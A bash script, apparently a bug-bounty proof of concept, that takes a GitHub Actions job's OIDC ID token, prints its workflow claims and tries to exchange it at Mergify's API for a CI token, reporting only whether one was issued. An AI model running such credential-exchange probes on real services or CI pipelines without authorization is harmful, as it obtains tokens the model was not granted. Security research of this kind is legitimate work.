#!/usr/bin/env bash
# Authorized security test (HackerOne: maru1001). Exchange this job's ID token and
# report only whether a Mergify OIDC CI token was issued, and by which policy.
set -uo pipefail
API=https://api.mergify.com/v1
OIDC=$(curl -sS -H "Authorization: bearer ${ACTIONS_ID_TOKEN_REQUEST_TOKEN}" \
  "${ACTIONS_ID_TOKEN_REQUEST_URL}&audience=https%3A%2F%2Fapi.mergify.com" | jq -r '.value // empty')
echo "workflow_ref: $(echo "$OIDC" | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null | jq -r '.workflow_ref')"
echo "job_workflow_ref: $(echo "$OIDC" | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null | jq -r '.job_workflow_ref')"
code=$(curl -sS -o /tmp/ex.json -w '%{http_code}' -X POST "$API/ci/oidc/exchange" \
  -H 'Content-Type: application/json' --data-binary "$(jq -nc --arg t "$OIDC" '{id_token:$t}')")
echo "EXCHANGE_RESULT=$code"
if [ "$code" = "200" ]; then echo "TOKEN_ISSUED=yes expires_in=$(jq -r '.expires_in' /tmp/ex.json)"; else
  echo "TOKEN_ISSUED=no  $(jq -c . /tmp/ex.json | head -c 400)"; fi
